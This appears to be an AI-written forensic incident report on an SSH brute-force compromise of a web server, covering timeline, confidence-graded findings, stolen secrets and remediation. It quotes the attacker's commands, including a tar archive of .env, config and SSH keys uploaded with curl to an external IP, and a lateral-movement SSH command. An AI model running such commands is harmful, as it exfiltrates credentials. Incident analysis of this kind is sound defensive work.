All 10 claims accepted. Here is the final incident report.

---

# Incident Report — web01 (Ubuntu 22.04 LTS)

## Executive Summary

On **April 13**, an external attacker at **198.51.100.147** compromised the `deploy` service account on web01 via SSH password brute-force. During a 24-minute session (02:13–02:37 UTC), the attacker performed reconnaissance, read application secrets, **exfiltrated sensitive data** (database credentials, app config, and SSH private keys), and **attempted lateral movement** to an internal host. No persistence was installed — this was a smash-and-grab operation.

## Attack Timeline

| Time (Apr 13) | Event | Evidence |
|---|---|---|
| 02:11:00 | Brute-force begins — 46 failed password attempts against `deploy`, ~3 sec apart | auth.log lines 225–270 |
| 02:13:15 | Last failed attempt | auth.log line 270 |
| 02:13:22 | **Password accepted** — attacker logs in as `deploy` | auth.log line 271 |
| ~02:14–02:16 | Recon: `id`, `uname -a`, `cat /etc/passwd` | .bash_history lines 14–16 |
| ~02:17 | Reads application secrets: `cat /var/www/shop/.env` | .bash_history line 18 |
| ~02:18–02:20 | Stages exfil archive: `tar czf /tmp/.c.tgz` containing `.env`, `config/`, `.ssh/` | .bash_history line 19 |
| ~02:20 | **Exfiltrates data** via `curl -s -T /tmp/.c.tgz http://198.51.100.147:8000/u` | .bash_history line 20 |
| ~02:21 | Cleans up staging file: `rm -f /tmp/.c.tgz` | .bash_history line 21 |
| ~02:25 | **Lateral movement attempt**: SSH to `deploy@10.20.0.31` using stolen ed25519 key | .bash_history line 23 |
| 02:37:42 | Session ends | auth.log line 275 |

## Findings by Confidence

### CONFIRMED (independently verified)

1. **Brute-force attack** — 46 failed SSH password attempts from 198.51.100.147 targeting the `deploy` account over 2 minutes. The 3-second spacing is consistent with automated tooling (Hydra, Medusa, etc.). *Why confident: exact count verified against raw auth.log.*

2. **Successful compromise** — Password accepted for `deploy` from the same attacker IP 7 seconds after the last failure (auth.log line 271). *Why confident: verified independently — same IP appears in both failed and accepted entries.*

3. **Data exfiltration** — The attacker archived and uploaded three sensitive targets to their own server:
   - `/var/www/shop/.env` — Laravel environment file (database passwords, API keys, APP_KEY)
   - `/var/www/shop/config/` — full application configuration directory
   - `/home/deploy/.ssh/` — SSH private keys for the deploy account
   
   The archive was uploaded via HTTP PUT (`curl -T`) to `http://198.51.100.147:8000/u` and then deleted. *Why confirmed: commands appear verbatim in deploy's .bash_history lines 19–21.*

4. **Lateral movement attempt** — Attacker SSH'd to `deploy@10.20.0.31` using the deploy account's ed25519 key, with `StrictHostKeyChecking=no` to suppress prompts. *Why confirmed: command appears in .bash_history line 23.*

5. **No persistence installed** — No cron jobs, systemd units, authorized_keys modifications, backdoor users, or ld.so.preload changes found. No new user accounts created. *Why confirmed: persistence scanner and user-event analysis both returned clean.*

### INFERENCE (strong but indirect)

6. **No privilege escalation occurred** — The attacker operated entirely as `deploy`. No sudo entries for the deploy user exist in auth.log. All sudo activity belongs to `alice` performing routine system administration from internal IPs. *Why inference rather than confirmed: absence of evidence is not conclusive proof — the attacker might have used techniques not logged.*

### UNCERTAIN

7. **Lateral movement outcome** — Whether the SSH connection to 10.20.0.31 succeeded cannot be determined from web01's evidence alone. The target host's logs are needed. *Why uncertain: the command exists in history (attempt confirmed), but the result is unknown.*

## What Was Taken

| Data | Risk |
|---|---|
| `/var/www/shop/.env` | Database credentials, API keys, application encryption key (APP_KEY) — full application compromise possible |
| `/var/www/shop/config/` | Complete Laravel config — may include mail, queue, cache, and third-party service credentials |
| `/home/deploy/.ssh/` | SSH private keys — enables impersonation of the deploy account to any host that trusts those keys (including 10.20.0.31) |

## Root Cause

The `deploy` service account had **SSH password authentication enabled** with a password weak enough to be cracked in 46 attempts. All legitimate access to web01 was via public-key authentication from internal 10.20.0.x addresses — password auth should not have been exposed to the internet.

## Recommended Immediate Actions

1. **Rotate all secrets** in `/var/www/shop/.env` and `/var/www/shop/config/` — database passwords, API keys, APP_KEY
2. **Revoke and regenerate** the deploy account's SSH keys across all hosts
3. **Investigate 10.20.0.31** for signs of compromise via the stolen SSH key
4. **Disable SSH password authentication** server-wide (`PasswordAuthentication no` in sshd_config)
5. **Block 198.51.100.147** at the perimeter firewall
6. **Enforce key-only SSH** for all service accounts; consider fail2ban or rate-limiting for remaining password-enabled accounts